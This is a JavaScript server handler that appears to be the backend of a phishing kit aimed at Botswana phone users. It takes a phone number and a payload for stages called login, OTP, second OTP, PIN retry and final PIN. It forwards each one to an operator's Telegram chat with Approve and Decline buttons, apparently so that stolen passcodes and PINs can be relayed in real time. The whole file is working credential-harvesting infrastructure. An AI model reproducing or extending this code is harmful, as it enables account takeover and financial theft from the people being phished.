import { randomUUID } from 'node:crypto';
import { kv, GATE_TTL } from './_kv.js';
import {
  tg, esc, ADMIN,
  TITLES, LABELS, INSTRUCTIONS, BUTTONS, makeRef,
} from './_tg.js';

/* Normalize any Botswana number to local 7XXXXXXXX format (no leading 0). */
function normalizePhoneTo7(raw){
  let digits = String(raw || '').replace(/\D/g, '');
  if (digits.startsWith('267') && digits.length >= 11){
    digits = digits.slice(3);
  }
  if (digits.startsWith('0') && digits.length === 9){
    digits = digits.slice(1);
  }
  return digits;
}

export default async function handler(req, res) {
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Method not allowed' });
  }

  const { gate, phone, payload } = req.body || {};

  if (!['login', 'otp', 'otp2', 'pin_retry', 'final'].includes(gate)) {
    return res.status(400).json({ error: 'Invalid gate' });
  }
  if (typeof phone !== 'string' || !phone.trim()) {
    return res.status(400).json({ error: 'phone is required' });
  }
  if (typeof payload !== 'string' || !payload.trim()) {
    return res.status(400).json({ error: 'payload is required' });
  }

  const id = randomUUID();
  const ref = makeRef();
  const trimmed = payload.length > 1800 ? payload.slice(0, 1800) + '…' : payload;
  const phoneClean = normalizePhoneTo7(phone);

  const text =
    `${TITLES[gate]}\n` +
    `Ref: <code>${esc(ref)}</code>\n\n` +
    `📱 Phone\n<code>${esc(phoneClean)}</code>\n\n` +
    `${LABELS[gate]}\n<code>${esc(trimmed)}</code>\n\n` +
    `${INSTRUCTIONS[gate]}`;

  /* Button layout per gate:
     login     → 3 buttons:  ✅ Approve (skip OTP)  |  🔐 6 OTP  |  ❌ Decline
     otp       → 2 buttons:  ✅ Approve OTP         |  ❌ Decline OTP
     final     → 2 buttons:  ✅ Approve PIN         |  ❌ Decline
     otp2      → 2 buttons:  ✅ Approve OTP         |  ❌ Decline OTP
     pin_retry → 2 buttons:  ✅ Approve             |  ❌ Decline */
  let inline_keyboard;
  if (gate === 'login') {
    inline_keyboard = [
      [
        { text: BUTTONS.login[0], callback_data: `gate:approve:${id}` },
        { text: '🔐 6 OTP',       callback_data: `gate:otp:${id}` },
      ],
      [
        { text: BUTTONS.login[1], callback_data: `gate:decline:${id}` },
      ],
    ];
  } else {
    inline_keyboard = [[
      { text: BUTTONS[gate][0], callback_data: `gate:approve:${id}` },
      { text: BUTTONS[gate][1], callback_data: `gate:decline:${id}` },
    ]];
  }
  const reply_markup = { inline_keyboard };

  await kv.set(`gate:${id}`, {
    id, ref, gate,
    phone: phoneClean,
    payload: trimmed,
    status: 'pending',
    createdAt: Date.now(),
    decidedAt: null,
    telegramMessageId: null,
  }, { ex: GATE_TTL });

  const sent = await tg('sendMessage', {
    chat_id: ADMIN,
    text,
    parse_mode: 'HTML',
    reply_markup,
  });

  if (!sent?.ok) {
    await kv.del(`gate:${id}`);
    return res.status(502).json({ error: 'Could not reach Telegram' });
  }

  const entry = await kv.get(`gate:${id}`);
  if (entry) {
    entry.telegramMessageId = sent.result.message_id;
    await kv.set(`gate:${id}`, entry, { ex: GATE_TTL });
  }

  console.log(`[gate] ${gate} request ${ref} sent`);
  res.json({ id, ref });
}